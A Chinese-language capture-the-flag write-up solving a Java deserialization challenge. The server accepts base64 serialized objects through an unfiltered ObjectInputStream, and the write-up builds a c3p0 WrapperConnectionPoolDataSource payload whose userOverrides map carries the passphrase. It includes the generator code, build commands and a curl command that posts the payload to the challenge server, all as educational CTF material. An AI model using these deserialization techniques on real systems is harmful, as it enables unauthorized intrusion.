# random 门解法：形状匹配与 c3p0 的 `userOverrides`

> 题面："可莉炸弹！！！"；"可爱的炮弹会给你找到通关出口的。这本书只收 base64，以 rO0 开头。"
> 三门里**唯一没有黑名单**的一门——用的是原生 `ObjectInputStream`，所以连 gadget 链都不用，直接造一个"形状对"的对象。

---

## 〇、先给结论

判定只看一件事：反序列化出来的对象 `back`，**有没有一个 public 无参 `getUserOverrides()` 方法、返回一个 Map、Map 里 `"word"` 键的值正好是口令**。它不做任何类型检查——这是一道**形状匹配**（duck typing）题。

恰好 c3p0 连接池库里的 `WrapperConnectionPoolDataSource` 有这个方法、也有这个字段，而且字段能被序列化带进去。于是 payload 就是：一个 `WrapperConnectionPoolDataSource` 对象，`userOverrides` 字段里塞 `{word=c3p0#PoolBackedDataSource}`。

**实测 30093 点亮。**

---

## 一、前置知识

### 1.1 形状匹配（duck typing）判定

服务端不检查 `back` 是哪个类，只看"方法名 + 返回值形状"：

```java
((Map) back.getClass().getMethod("getUserOverrides", new Class[0])
                       .invoke(back, new Object[0])).get("word")
```

"如果它走路像鸭子、叫声像鸭子，就当它是鸭子"。这类判定的突破口不是"伪造类型"，而是**在现成的库里找一个方法名和返回类型都撞上的类**。

### 1.2 自定义 `writeObject` / `readObject` 与字段归属

Java 序列化对字段的处理有个关键规则：

- 类若定义了 `private void writeObject(ObjectOutputStream)`，JDK 调它来写字段，**默认序列化就不做了**。
- 这个钩子**只管当前类自己声明的字段**，父类字段由父类的 `writeObject` 管。
- 子类**新加的字段**，如果子类没有自己的 `writeObject`，就走默认序列化——按字段名 + 值原样写进流。

这就是本题的核心机关：c3p0 的两个类，一个是坑、一个是路。

### 1.3 反射调 getter（为什么 RASP 没拦）

`KleeBook.nested` 里明明白白有 `Method.invoke`，而 RASP 拦 `Method.invoke`——为什么不炸？

因为 RASP 的放行条件之一是**调用栈全在白名单包**（`java.`/`jdk.`/`jakarta.`/`org.eclipse.jetty.`/`ctf.blueshark.`）。这次 `invoke` 是 `KleeBook.nested` 自己调的，栈里全是 `ctf.blueshark.*` 和 JDK 类，`trusted()` 直接放行。RASP 拦的是**注入代码**发起的调用，服务端自己的代码调用不算。

---

## 二、源码：判定层

### 2.1 输入（和 cc 门一样的 `b64`）

```java
String text = req.getParameter("b64");
if (text == null) {
    text = new String(req.getInputStream().readNBytes(1000000), StandardCharsets.US_ASCII);
}
if (!(text = text.replaceAll("\\s", "")).startsWith("rO0")) {
    throw new IllegalArgumentException("want base64");
}
return Base64.getMimeDecoder().decode(text);
```

### 2.2 反序列化：原生 `ObjectInputStream`

```java
Object back;
try (ObjectInputStream in = new ObjectInputStream(new ByteArrayInputStream(body(req)))) {
    back = in.readObject();
}
if (KleeBook.INSCRIPTION.equals(KleeBook.nested(back))) {
    Shell.submit("random", KleeBook.INSCRIPTION.getBytes(StandardCharsets.UTF_8));
}
```

**注意这里是 `new ObjectInputStream`，不是 cc 门那个 `SerialKiller`**。没有 `resolveClass` 黑名单，任何类都能进。这是 random 门比 cc 门简单一个数量级的原因。

### 2.3 形状判定（`KleeBook.nested`）

```java
public static final String INSCRIPTION = "c3p0#PoolBackedDataSource";

static String nested(Object back) {
    try {
        Object value = ((Map) back.getClass()
            .getMethod("getUserOverrides", new Class[0])   // ① public 无参 getUserOverrides
            .invoke(back, new Object[0])                    // ② 调它
        ).get("word");                                       // ③ 返回 Map，取 word 键
        return value instanceof String ? (String)value : null;
    } catch (Throwable ignored) {
        return null;
    }
}
```

把要求摊开：**`back` 要有一个 public 无参 `getUserOverrides()`，返回 Map，Map 的 `"word"` 键是字符串且等于 `c3p0#PoolBackedDataSource`**。任何一步抛异常都被 `catch(Throwable)` 吞掉，返回 null → 判定失败。

### 2.4 报账

`Shell.submit("random", ...)` → 正则 `[\p{IsHan}A-Za-z0-9#._:/(),\-]{1,80}` 放行 `c3p0#PoolBackedDataSource` → `Lobby.offer("random", 口令)` → 点亮。跟 cc 门共用同一个 `Shell`/`Lobby`。

---

## 三、漏洞：为什么 c3p0 正好撞上

```mermaid
flowchart TD
    A[判定要: getUserOverrides 返回 Map<br/>含 word=c3p0#35;PoolBackedDataSource] --> B{哪个库的类<br/>长得像?}
    B --> C[c3p0 连接池库]
    C --> D[WrapperConnectionPoolDataSource<br/>有 getUserOverrides 方法]
    D --> E{userOverrides 字段<br/>能进序列化流吗?}
    E -->|子类字段 默认序列化| F[能 → 走通]
    E -->|父类字段 自定义 writeObject| G[不能 → 坑]
```

### 3.1 方法确实存在

c3p0 的 `WrapperConnectionPoolDataSource`（WCPDS）里有：

```java
// WrapperConnectionPoolDataSource.java:229
public Map getUserOverrides() {
    return this.userOverrides;
}
```

它本来是用来按用户名覆盖连接池配置的，跟这题毫无关系——**这是巧合，不是为这题留的后门**。但方法名和返回值刚好撞上服务端要的形状。

### 3.2 字段能被序列化带进去（关键）

反编译核对字段归属：

```java
// WrapperConnectionPoolDataSource.java:50 —— 子类自己的实例字段
Map userOverrides;                    // 非 transient，子类没有自己的 writeObject

// 父类 WrapperConnectionPoolDataSourceBase.java:456
private void writeObject(ObjectOutputStream oos) throws IOException {
    oos.writeShort(1);
    ...
    oos.writeObject(this.userOverridesAsString);   // 父类只写这个 String
    ...
}
```

父类有一套自定义 `writeObject`，但**它只管父类自己声明的字段**（写的是 `userOverridesAsString`，一个字符串）。`userOverrides` 是**子类新加的字段**，父类那套不管它；子类自己又没有 `writeObject`，所以这个字段走**默认序列化**——字段名和值原样进流。

这跟 cc 门 `ShelfNote.spoken` 是同一个道理：服务端 `defaultReadObject` 按字段名恢复。

### 3.3 为什么不能用 `PoolBackedDataSource`

**这是本题最大的坑**：名字里带 `PoolBackedDataSource`、口令也叫 `c3p0#PoolBackedDataSource`，很容易以为要用 `PoolBackedDataSource` 这个类。但它的 `writeObject` 只写 `short 1`，业务字段全 `transient`——反序列化后 `getUserOverrides()` 必是 null。只有 `WrapperConnectionPoolDataSource` 的 `userOverrides` 走默认序列化，才带得进去。

> 口令 `c3p0#PoolBackedDataSource` 是**报账文本**，不是"要用的类名"。

---

## 四、利用：生成器逐行对照

`AI-trace/c3work/MakeC3.java`：

```java
WrapperConnectionPoolDataSource ds = new WrapperConnectionPoolDataSource();   // ① 造对象

Map<String,String> m = new HashMap<String,String>();
m.put("word", "c3p0#PoolBackedDataSource");                                   // ② 口令放进 Map

Field f = WrapperConnectionPoolDataSource.class.getDeclaredField("userOverrides");
f.setAccessible(true);
f.set(ds, m);                                                                 // ③ 本地反射塞字段

ByteArrayOutputStream bos = new ByteArrayOutputStream();
ObjectOutputStream oos = new ObjectOutputStream(bos);
oos.writeObject(ds);                                                          // ④ 序列化
oos.close();
```

**本地用反射改字段**和 cc 门**手写冒牌类**是两种不同手法，但目的一样：让流里带一个服务端认识的类，字段名和值对齐。区别只是 random 门有真实的 c3p0 库在手，不用自己仿类。

生成器还带一段**本地自检**（第 26–31 行）：把刚序列化的字节立刻反序列化回来，验证 `getUserOverrides()` 拿到 Map、`word` 键是口令。这段只在本机跑，不碰靶机——确认字段真的进了流才写 payload。

服务端走一遍：

```mermaid
flowchart LR
    A[readObject<br/>还原 WCPDS] --> B[userOverrides<br/>从流恢复成 Map]
    B --> C[nested 反射调<br/>getUserOverrides]
    C --> D[get word<br/>命中口令]
    D --> E[INSCRIPTION.equals 成立]
    E --> F[submit random<br/>Lobby.offer → 点亮]
```

payload 是 `AI-trace/c3work/payload_random.txt`（2548 B，一行 base64），**30093 上实测点亮**。

---

## 五、编译与投递（本机验证）

```bash
cd ~/web/小蓝鲨的挑战
CP="$HOME/web/java/c3p0.jar:$HOME/web/java/mchange-commons.jar"
javac -cp "$CP" -d random random/MakeC3.java
java -cp "${CP}:random" MakeC3
```

逐条讲：

- **`CP=...`** 用 `$HOME` 而不是 `~`：`~` 只在词首展开，冒号后面那个不展开，会变成字面量路径导致 `Indirector` 找不到（踩过的坑）。
- **`javac -cp "$CP"`**：编译期给两个 jar（c3p0 的类 + mchange 工具类），javac 才能解析 `import com.mchange.v2.c3p0...`。**不要**加 `source_codes/cc` 源码目录。
- **`java -cp "${CP}:random"`**：运行期 classpath 必须**同时**含两个 jar 和 `random/`（后者提供 `MakeC3.class`）。zsh 下 `$CP:random` 会被当成变量名，必须 `${CP}` 加花括号。

运行后应打印：

```
magic=rO0AB
size=2548
class=com.mchange.v2.c3p0.WrapperConnectionPoolDataSource
getUserOverrides={word=c3p0#PoolBackedDataSource}
word=c3p0#PoolBackedDataSource
```

最后一行出现口令，就说明 `userOverrides` 真的进了序列化流。

> `MakeC3.java` 最后用相对路径 `new PrintWriter("payload_random.txt")`，payload 写在**当前工作目录**，不是 `random/` 子目录。

投递（POST 到 random 门的 `/`，Servlet 挂根路径；以首页表单实际 action 为准）：

```bash
curl -sS -X POST 'http://challenge.imxbt.cn:PORT/' \
  --data-urlencode 'b64@payload_random.txt' -o /dev/null -w '%{http_code}\n'
curl -sS 'http://challenge.imxbt.cn:PORT/' | grep -A3 'tome random'
```

出现 `tome random got` 且 `<em>已点亮</em>` 即成功。303 正常。

---

## 六、知识点清单

1. **形状匹配 / duck typing**：判定不看类型，只看"方法名 + 返回值形状" → 去现成库里找撞上形状的类
2. 原生 `ObjectInputStream` 无黑名单（对比 cc 门的 `SerialKiller`）→ 本门不需要 gadget 链
3. 自定义 `writeObject` 只管本类字段；**子类新字段走默认序列化** → c3p0 的 `userOverrides` 能被带进流
4. 望文生义的坑：口令 `c3p0#PoolBackedDataSource` 是报账文本，不是要实例化的类名；`PoolBackedDataSource` 的字段全 transient，不能用
5. 本地反射塞字段 vs 手写冒牌类：两种让"流里带对类名和字段"的手法
6. RASP 的 `trusted()` 放行：服务端自己代码里的 `Method.invoke` 不算攻击；只拦注入代码发起的调用
7. shell 环境变量 `~` 在冒号后不展开、`zsh` 变量拼接要 `${VAR}`——classpath 的两个经典坑
